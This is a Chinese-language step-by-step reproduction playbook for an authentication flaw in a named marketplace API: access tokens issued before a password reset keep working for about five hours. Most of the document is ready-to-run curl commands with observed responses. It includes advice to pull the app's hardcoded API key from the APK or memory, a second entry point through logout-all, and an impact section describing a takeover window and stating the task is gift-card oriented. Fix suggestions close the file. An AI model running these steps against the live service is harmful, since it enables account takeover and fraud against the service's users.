# OnePlace marketplace-api：密码重置后 access token 未被吊销（会话未真正终止）
# 复现手册 —— finding_id=1165 / task#182，2026-11-10 实测
# 目标：https://marketplace-api.oneplace-platform.com（Flutter/Dart App 后端，X-API-Key 硬前置门）
# 凭据一律用占位符：<API_KEY> / <EMAIL> / <OLDPWD> / <NEWPWD> / <RESET_CODE>

T=https://marketplace-api.oneplace-platform.com
K='X-API-Key: <API_KEY>'
DEV='samsung SM-G991B Android 13'
J='Content-Type: application/json'

# ---------- 0) 前置 ----------
# - 一枚能过网关的 X-API-Key（App 内置常量，从 APK / dart-heap 内存 / 流量中取）
# - 一个自有已注册账号 + 可控邮箱（收 6 位重置码，15 分钟内有效）
# - 该账号改密前已登录，保存 accessToken(AT_BASE) 与 refreshToken(RT_BASE)
# - 所有 curl 必须 --noproxy '*'：本机代理会把 200 改写成 403/代理页（最常见假阴性）

# ---------- 1) 基线登录（改密前），保存 AT_BASE / RT_BASE ----------
curl -sS --noproxy '*' -X POST "$T/app/api/v1/auth/login" \
  -H "$K" -H "$J" -H 'User-Agent: Dart/3.10 (dart:io)' \
  -d "{\"email\":\"<EMAIL>\",\"password\":\"<OLDPWD>\",\"deviceInfo\":\"$DEV\",\"appVersion\":\"1.0.9\"}" \
  | tee login_baseline.json
# 期望：200 {"reason":"LOGIN_SUCCESS","data":{"accessToken":"eyJhbGciOiJIUzUxMiJ9....","accessTokenExpiresIn":18000,"accountId":<id>}}
# 手动取出并固定住这两个值（后面判据全靠「改密前」的 AT）：
#   AT_BASE=...   RT_BASE=...

# ---------- 2) 触发重置信 ----------
curl -sS --noproxy '*' -X POST "$T/app/api/v1/auth/request-password-reset" \
  -H "$K" -H "$J" \
  -d "{\"email\":\"<EMAIL>\",\"verificationMethod\":\"EMAIL\",\"deviceInfo\":\"$DEV\"}"
# 期望：200 {"code":"200","reason":"PASSWORD_RESET_CODE_SENT"}

# ---------- 3) 改密（注意观察服务端的承诺文案） ----------
curl -sS --noproxy '*' -X POST "$T/app/api/v1/auth/reset-password" \
  -H "$K" -H "$J" \
  -d '{"resetCode":"<RESET_CODE>","newPassword":"<NEWPWD>","confirmPassword":"<NEWPWD>"}'
# 期望：200 {"reason":"PASSWORD_RESET_SUCCESS",
#            "message":"Password reset completed successfully. You have been logged out of all devices."}

# ---------- 4) 漏洞本体：用【改密前】的 AT_BASE 访问受保护接口 ----------
curl -sS --noproxy '*' -D - "$T/app/api/v1/profile" \
  -H "$K" -H "Authorization: Bearer $AT_BASE"
# 若承诺兑现应 401；实测 200 / ~434B：
# {"code":"200","reason":"SUCCESS","data":{"accountId":<id>,"customUserId":"...","email":"<EMAIL>",...}}
# => "logged out of all devices" 未兑现

# ---------- 5) 阴性对照（必做，排除公开接口导致的假阳性） ----------
curl -sS --noproxy '*' "$T/app/api/v1/profile" -H "$K"
# 实测 401 / 174B：
# {"error":"Unauthorized","message":"Access token is required. Please include 'Authorization: Bearer <token>' header"}
# 说明步骤 4 的 200 确由旧 token 撑起，而非端点本身开放

# ---------- 6) 边界界定：refresh 层确实已吊销 ----------
curl -sS --noproxy '*' -X POST "$T/app/api/v1/auth/refresh-token" \
  -H "$K" -H "$J" \
  -d "{\"refreshToken\":\"$RT_BASE\",\"deviceInfo\":\"$DEV\"}"
# 实测 400 / 206B：{"reason":"INVALID_REFRESH_TOKEN"}
# => 影响上限 = access token 剩余有效期（18000s / 5h），无法续期；故 medium 而非 high

# ---------- 判据汇总 ----------
# 成立：③ 改密响应含 "logged out of all devices"
#      + ④ 旧 AT 打 /profile 200 且返回本人 accountId
#      + ⑤ 无 Authorization 同端点 401
#      + ⑥ 旧 RT 换 token 400 INVALID_REFRESH_TOKEN（界定 5h 上限）
# 不成立：④ 返回 401 / 403 / token 失效类错误 → 目标做了完整撤销（token 版本号或黑名单），
#        本次不适用；若⑥仍 200 则可升级为可无限续期（严重度上调）

# ---------- 常见失败原因 ----------
# 1) 没加 --noproxy '*'：走本机 mitm/公司代理，200 变 403 或代理拦截页 —— 头号误判
# 2) 用改密后重新登录的新 AT 去测：必然 200，是假阳性，必须锁定「改密前」的 AT
# 3) 漏带 X-API-Key：网关层先挡，拿不到业务语义
# 4) resetCode 过期（15 分钟）或用旧密码重置流程重复消费：返回码错乱，需重新 request
# 5) 只测 /profile 一个端点就下结论：建议再挑 1-2 个 key+JWT 可达的只读接口复核同一窗口

# ---------- 同根因第二入口 ----------
# /app/api/v1/auth/logout-all 的语义为 "Revokes all refresh tokens"，
# 按同一实现推断其同样只撤 refresh，access 在剩余 5h 内继续存活 —— 可用完全相同的方法验证
# （改密步骤替换为调用 logout-all，其余判据不变）。

# ---------- 影响 ----------
# 任何已获取 access token 的一方（恶意 App、被窃 token、共享设备），
# 在受害者「改密自救」后仍可继续调用所有 key+JWT 可达接口最多 5 小时；
# 若目标业务面包含下单/支付/兑换/礼品卡目录（本任务即为获卡导向），
# 该窗口即为可继续操作的接管窗口。refresh 已吊销，不能无限续期。

# ---------- 修复建议 ----------
# 1) 引入 token 版本号或用户级 passwordChangedAt：校验 iat >= pwd_changed_at，否则 401
# 2) 或维护 access token 的 jti 撤销表 / 短 TTL + 强制 refresh 轮换
# 3) reset-password 与 logout-all 共用同一「全端下线」语义实现，避免只撤一层